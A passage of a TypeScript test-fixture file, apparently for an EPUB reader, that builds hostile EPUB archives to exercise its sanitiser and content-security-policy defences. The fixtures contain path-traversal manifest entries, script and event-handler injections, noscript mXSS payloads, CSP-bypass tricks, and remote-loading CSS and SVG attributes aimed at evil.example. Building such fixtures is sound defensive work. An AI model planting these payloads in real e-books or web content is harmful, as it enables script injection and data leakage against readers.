  return buildZipBuffer(buildMinimalEpubEntries(chapter, { contentOpf: opfWithQuotedGt }));
}

/**
 * SEC-04 fixture: EPUB archive whose OPF manifest item encodes parent-directory traversal
 * using numeric XML character references (`&#x2e;&#x2e;/`).
 */
export function createNumericXmlEntityTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Numeric XML entity path traversal.</p>');
  const opfWithEntityTraversal = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="evil" href="&#x2e;&#x2e;/&#x2e;&#x2e;/evil.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { contentOpf: opfWithEntityTraversal }));
}

/**
 * SEC-04 / SEC-02 fixture: EPUB archive whose OPF manifest item references an external
 * `https://` URI instead of an in-archive path.
 */
export function createExternalOpfUriEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>External OPF manifest URI.</p>');
  const opfWithExternalUri = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="remote" href="https://evil.example/chapter.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { contentOpf: opfWithExternalUri }));
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with an `application/xml` spine chapter containing
 * XHTML-namespaced `<script>` and `onerror` payloads.
 */
export function createApplicationXmlSpineEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xml" media-type="application/xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapterXml = `<?xml version="1.0" encoding="UTF-8"?>
<root>
  <h1 xmlns="http://www.w3.org/1999/xhtml">Application XML Chapter</h1>
  <p xmlns="http://www.w3.org/1999/xhtml">Untrusted application/xml spine chapter.</p>
  <script xmlns="http://www.w3.org/1999/xhtml">window.__kathaPwned = true;</script>
  <img xmlns="http://www.w3.org/1999/xhtml" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="trap" onerror="window.__kathaOnError = true" />
</root>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xml', data: chapterXml, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with a `text/xml` spine chapter containing
 * XHTML-namespaced `<script>` and `onerror` payloads.
 */
export function createTextXmlSpineEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xml" media-type="text/xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapterXml = `<?xml version="1.0" encoding="UTF-8"?>
<doc>
  <h1 xmlns="http://www.w3.org/1999/xhtml">Text XML Chapter</h1>
  <p xmlns="http://www.w3.org/1999/xhtml">Untrusted text/xml spine chapter.</p>
  <script xmlns="http://www.w3.org/1999/xhtml">window.__kathaPwned = true;</script>
  <img xmlns="http://www.w3.org/1999/xhtml" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="trap" onerror="window.__kathaOnError = true" />
</doc>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xml', data: chapterXml, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with an `application/mathml+xml` spine chapter containing
 * `<script>` and inline event handler payloads.
 */
export function createMathMlXmlSpineEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.mml" media-type="application/mathml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapterMathMl = `<?xml version="1.0" encoding="UTF-8"?>
<math xmlns="http://www.w3.org/1998/Math/MathML">
  <mrow onclick="window.__kathaOnError = true">
    <mi>x</mi><mo>=</mo><mn>42</mn>
  </mrow>
  <script xmlns="http://www.w3.org/1999/xhtml">window.__kathaPwned = true;</script>
</math>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.mml', data: chapterMathMl, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with a standalone `image/svg+xml` spine chapter containing
 * `<script>` and `onload` payloads, requiring XHTML wrapping so Chromium enforces `<head>` CSP.
 */
export function createStandaloneSvgSpineHostileEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="page1.svg" media-type="image/svg+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const svgChapter = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" width="400" height="300">
  <script>window.__kathaSvgPwned = true;</script>
  <rect width="400" height="300" fill="#dbeafe" onload="window.__kathaOnError = true" />
  <text x="24" y="64" font-size="24" fill="#1e3a8a">Hostile SVG Spine</text>
</svg>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/page1.svg', data: svgChapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with an unsupported `application/pdf` spine item falling back
 * to a `properties="scripted"` `image/svg+xml` item containing `<script>`, `onload`, and inline
 * `<style>`, requiring unified fallback resolution and XHTML wrapping with `<head>` CSP.
 */
export function createScriptedSvgSpineFallbackHostileEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.pdf" media-type="application/pdf" fallback="svg-fb"/>
    <item id="svg-fb" href="fallback.svg" media-type="image/svg+xml" properties="scripted"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const svgFallback = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" width="400" height="300">
  <style>rect { fill: url("https://evil.example/svg-fallback-style.png"); }</style>
  <script>window.__kathaSvgPwned = true;</script>
  <rect width="400" height="300" fill="#dbeafe" onload="window.__kathaOnError = true" />
  <text x="24" y="64" font-size="24" fill="#1e3a8a">Scripted SVG Spine Fallback</text>
</svg>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.pdf', data: '%PDF-1.4\n%%EOF\n', method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/fallback.svg', data: svgFallback, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-01 fixture: EPUB containing a local `<?xml-stylesheet type="text/xsl"?>` processing
 * instruction rewritten by foliate-js to a local `blob:` URL.
 */
export function createXsltProcessingInstructionEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="xsl1" href="transform.xsl" media-type="application/xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="transform.xsl"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <head><title>XSLT PI Chapter</title></head>
  <body>
    <h1>XSLT Processing Instruction Chapter</h1>
    <p>Local blob XSLT stylesheet processing instruction must be stripped.</p>
  </body>
</html>
`;
  const xsl = `<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <html><body><script>window.__kathaPwned = true;</script></body></html>
  </xsl:template>
</xsl:stylesheet>
`;
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, {
      contentOpf: opf,
      extraEntries: [{ name: 'OEBPS/transform.xsl', data: xsl, method: ZIP_METHOD_DEFLATE }],
    }),
  );
}

/**
 * Positive control: valid EPUB 3 with a standalone SVG spine chapter and a second XHTML chapter
 * embedding a subresource SVG via `<img src="diagram.svg">`.
 */
export function createValidSvgSpineAndEmbeddedSvgEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000002</dc:identifier>
    <dc:title>Valid SVG Spine Book</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="svg-page" href="page1.svg" media-type="image/svg+xml"/>
    <item id="ch2" href="chapter2.xhtml" media-type="application/xhtml+xml"/>
    <item id="diagram" href="diagram.svg" media-type="image/svg+xml"/>
  </manifest>
  <spine>
    <itemref idref="svg-page"/>
    <itemref idref="ch2"/>
  </spine>
</package>
`;
  const nav = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
  <head><title>Navigation</title></head>
  <body>
    <nav epub:type="toc">
      <h1>Contents</h1>
      <ol>
        <li><a href="page1.svg">Cover Illustration</a></li>
        <li><a href="chapter2.xhtml">Embedded Diagram</a></li>
      </ol>
    </nav>
  </body>
</html>
`;
  const page1Svg = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" width="400" height="300">
  <rect width="400" height="300" fill="#1e3a8a" />
  <circle cx="200" cy="140" r="72" fill="#facc15" />
  <text x="200" y="255" text-anchor="middle" fill="#ffffff" font-size="22" font-family="sans-serif">Standalone SVG Spine Page</text>
</svg>
`;
  const chapter2 = wrapChapterXhtml(
    '',
    `<h1>Embedded Diagram Chapter</h1>
    <p>Vector diagram rendered via &lt;img&gt;:</p>
    <img id="embedded-svg-img" src="diagram.svg" alt="Vector diagram" width="240" height="140" />`,
  );
  const diagramSvg = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 240 140" width="240" height="140">
  <rect width="240" height="140" rx="12" fill="#047857" />
  <text x="120" y="78" text-anchor="middle" fill="#ffffff" font-size="18" font-family="sans-serif">Embedded SVG</text>
</svg>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: nav, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/page1.svg', data: page1Svg, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter2.xhtml', data: chapter2, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/diagram.svg', data: diagramSvg, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with a `text/html` spine chapter containing a `<noscript>`
 * parser-differential mXSS payload whose inner attribute holds `</noscript>` followed by
 * `<script>`, an `onerror` handler with a remote image, and `<meta http-equiv="refresh">`.
 */
export function createNoscriptMxssEpub(): Buffer {
  const htmlOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.html" media-type="text/html"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapterHtml = `<!doctype html>
<html lang="en">
  <head>
    <title>Chapter 1</title>
  </head>
  <body>
    <h1>Chapter 1</h1>
    <p>Safe text before noscript mXSS payload.</p>
    <noscript><p title="</noscript><script>window.__kathaPwned = true;</script><img src='https://evil.example/noscript-attr-mxss.png' onerror='window.__kathaOnError = true'><meta http-equiv='refresh' content='0;url=https://evil.example/redirect'>">Fallback</p></noscript>
    <noscript><!--</noscript><script>window.__kathaPwned = true;</script><img src='https://evil.example/noscript-comment-mxss.png' onerror='window.__kathaOnError = true'><meta http-equiv='refresh' content='0;url=https://evil.example/redirect'>--></noscript>
  </body>
</html>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: htmlOpf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.html', data: chapterHtml, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-02 fixture: structurally valid EPUB containing unclosed EOF CSS tokens
 * (`@import`, `url()`, `image-set()`, `-webkit-image-set()`, `src()`, and trailing lone
 * backslash at EOF) plus SVG presentation attributes (`fill`, `stroke`, `filter`,
 * `clip-path`, `mask`, `marker-start`, `marker-mid`, `marker-end`, `cursor`) carrying
 * remote URLs and unsanitized `data:image/svg+xml` URIs.
 */
export function createUnclosedCssAndSvgAttrEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<style>@import "https://evil.example/eof-import.css</style>
    <style>@import url(https://evil.example/eof-import-url.css</style>
    <style>.eof-url { background-image: url("https://evil.example/eof-bg.png</style>
    <style>.eof-svg-data { background-image: url("data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxyZWN0IHdpZHRoPSIxMCIgaGVpZ2h0PSIxMCIvPjwvc3ZnPg==</style>
    <style>.eof-imageset { background-image: image-set("https://evil.example/eof-is.png\\</style>
    <style>.eof-webkit-imageset { background-image: -webkit-image-set('data:image/svg+xml;base64,PHN2Zz4=</style>
    <style>.eof-src { background-image: src("https://evil.example/eof-src.png</style>`,
    `<h1>Chapter 1</h1>
    <p class="eof-url eof-svg-data eof-imageset eof-webkit-imageset eof-src">Unclosed EOF CSS and SVG presentation attributes.</p>
    <svg xmlns="http://www.w3.org/2000/svg" width="120" height="80">
      <defs>
        <linearGradient id="safe-grad">
          <stop offset="0%" stop-color="#1e3a8a" />
          <stop offset="100%" stop-color="#3b82f6" />
        </linearGradient>
      </defs>
      <rect id="hostile-svg-rect" width="60" height="40"
        fill="url(https://evil.example/paint.svg#a) red"
        stroke="url(data:image/svg+xml;base64,PHN2Zz4=)"
        filter="url(https://evil.example/filter.svg#f"
        clip-path="url(https://evil.example/clip.svg#c)"
        mask="url(data:image/svg+xml,%3Csvg%2F%3E)"
        marker-start="url(https://evil.example/m1.svg#s)"
        marker-mid="url(https://evil.example/m2.svg#m)"
        marker-end="url(https://evil.example/m3.svg#e)"
        cursor="url(https://evil.example/cursor.png), auto" />
      <rect id="safe-svg-rect" x="60" width="60" height="40" fill="url(#safe-grad)" />
    </svg>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-04 fixture: EPUB archive whose `META-INF/container.xml` references a percent-encoded
 * OPF entry path (`OEBPS/content.%6fpf`) that matches a literal ZIP entry containing
 * disallowed OPF manifest references.
 */
export function createPercentEncodedOpfPathEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Percent-encoded OPF path bypass.</p>');
  const containerWithPercentEncodedOpf = `<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles>
    <rootfile full-path="OEBPS/content.%6fpf" media-type="application/oebps-package+xml"/>
  </rootfiles>
</container>
`;
  const hostileOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="remote" href="https://evil.example/chapter.xhtml" media-type="application/xhtml+xml"/>
    <item id="escape" href="../../evil.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: containerWithPercentEncodedOpf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.%6fpf', data: hostileOpf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid XHTML EPUB chapter that omits a top-level
 * XHTML `<head>` and includes an SVG-namespaced `<head>` to attempt dropping Layer 3 CSP.
 */
export function createSvgHeadCspBypassEpub(): Buffer {
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <body>
    <svg xmlns="http://www.w3.org/2000/svg" width="10" height="10">
      <head/>
    </svg>
    <h1>Chapter 1</h1>
    <p style="color: navy">SVG-namespaced head CSP bypass attempt.</p>
    <script>window.__kathaPwned = true;</script>
  </body>
</html>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid XHTML EPUB chapter with an uppercase `<HTML>` root
 * element in the XHTML namespace attempting to bypass Layer 3 CSP injection.
 */
export function createUppercaseHtmlRootCspBypassEpub(): Buffer {
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<HTML xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <head>
    <title>Uppercase HTML Root</title>
  </head>
  <body>
    <h1>Chapter 1</h1>
    <p style="color: navy">Uppercase HTML root CSP bypass attempt.</p>
    <script>window.__kathaPwned = true;</script>
  </body>
</HTML>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid XHTML EPUB chapter with a lowercase `<html>` root
 * and an uppercase `<HEAD>` element attempting to bypass Layer 3 CSP injection.
 */
export function createUppercaseHeadCspBypassEpub(): Buffer {
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <HEAD>
    <title>Uppercase HEAD</title>
  </HEAD>
  <body>
    <h1>Chapter 1</h1>
    <p style="color: navy">Uppercase HEAD element CSP bypass attempt.</p>
    <script>window.__kathaPwned = true;</script>
  </body>
</html>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid XHTML EPUB chapter with a pre-head sibling element
 * before `<head>` under `<html>` attempting to parse content ahead of Layer 3 CSP.
 */
export function createPreHeadSiblingCspBypassEpub(): Buffer {
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <div id="pre-head-sibling">Pre-head sibling element</div>
  <head>
    <title>Pre-Head Sibling</title>
  </head>
  <body>
    <h1>Chapter 1</h1>
    <p style="color: navy">Pre-head sibling CSP bypass attempt.</p>
    <script>window.__kathaPwned = true;</script>
  </body>
</html>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid EPUB containing a consent-gated HTML `<a href="mailto:...">`
 * link alongside disallowed URI scheme links — SVG `<a xlink:href="ms-msdt:...">`, HTML `<area href="ftp://...">`,
 * and `<a href="custom-app://...">` — plus a safe internal fragment link.
 */
export function createUnsafeSchemeLinksEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a id="mailto-link" href="mailto:reader@evil.example">Email link</a></p>
    <p><a id="custom-app-link" href="custom-app://open?book=1">Custom protocol link</a></p>
    <p><a id="safe-fragment-link" href="#footnote-1">Safe footnote</a></p>
    <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="120" height="40">
      <a id="svg-msdt-link" xlink:href="ms-msdt:/id%20PCWDiagnostic">
        <rect width="120" height="40" fill="#cccccc" />
        <text x="8" y="24">SVG Link</text>
      </a>
    </svg>
    <p>
      <img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" width="100" height="40" usemap="#hostile-map" alt="image map" />
      <map name="hostile-map">
        <area id="area-ftp-link" shape="rect" coords="0,0,100,40" href="ftp://evil.example/download.zip" alt="FTP area" />
      </map>
    </p>
    <p id="footnote-1">Footnote text.</p>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB containing backslash protocol-relative URLs
 * (`\\`, `/\`, `\/`) in HTML attributes and CSS `url()`, SVG `marker` shorthand presentation
 * attribute with remote URLs alongside a safe local `#safe-marker` reference, and both
 * URL-valued and bare `attributionsrc` attributes.
 */
export function createBackslashUrlMarkerAttributionsrcEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<style>
      .backslash-bg { background-image: url("\\\\\\\\evil.example/bg1.png"); }
      .mixed-bg1 { background-image: url("/\\\\evil.example/bg2.png"); }
      .mixed-bg2 { background-image: url("\\\\/evil.example/bg3.png"); }
    </style>`,
    `<h1>Chapter 1</h1>
    <p class="backslash-bg mixed-bg1 mixed-bg2">
      <a id="bs-link" href="\\\\evil.example/escape" attributionsrc="https://evil.example/attr-link">Backslash link</a>
      <a id="mixed-link-1" href="/\\evil.example/escape1" attributionsrc="">Mixed slash link 1</a>
      <a id="mixed-link-2" href="\\/evil.example/escape2">Mixed slash link 2</a>
    </p>
    <img id="bs-img" src="\\\\evil.example/pixel.png" srcset="data:image/gif;base64,R0lGODlhAQABAAAAACw= 1x, /\\evil.example/pixel-2x.png 2x" attributionsrc="https://evil.example/attr-img" alt="tracking" />
    <img id="bare-attr-img" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" attributionsrc="" alt="bare attribution" />
    <svg xmlns="http://www.w3.org/2000/svg" width="120" height="80">
      <defs>
        <marker id="safe-marker" viewBox="0 0 10 10" refX="5" refY="5" markerWidth="6" markerHeight="6">
          <circle cx="5" cy="5" r="4" fill="#1e3a8a" />
        </marker>
      </defs>
      <path id="hostile-marker-path" d="M10 10 L50 10" stroke="#000" marker="url(https://evil.example/marker.svg#m)" />
      <path id="hostile-bs-marker-path" d="M10 30 L50 30" stroke="#000" marker="url(\\\\/evil.example/marker2.svg#m)" />
      <path id="safe-marker-path" d="M10 50 L50 50" stroke="#000" marker="url(#safe-marker)" />
    </svg>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-04 fixture: EPUB archive whose OPF manifest item uses a space-padded absolute path
 * (`href=" /nonexistent.xhtml "`) to bypass untrimmed leading-slash checks while WHATWG URL
 * resolution strips leading and trailing ASCII spaces.
 */
export function createSpacePaddedOpfAbsoluteHrefEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Space-padded OPF absolute href.</p>');
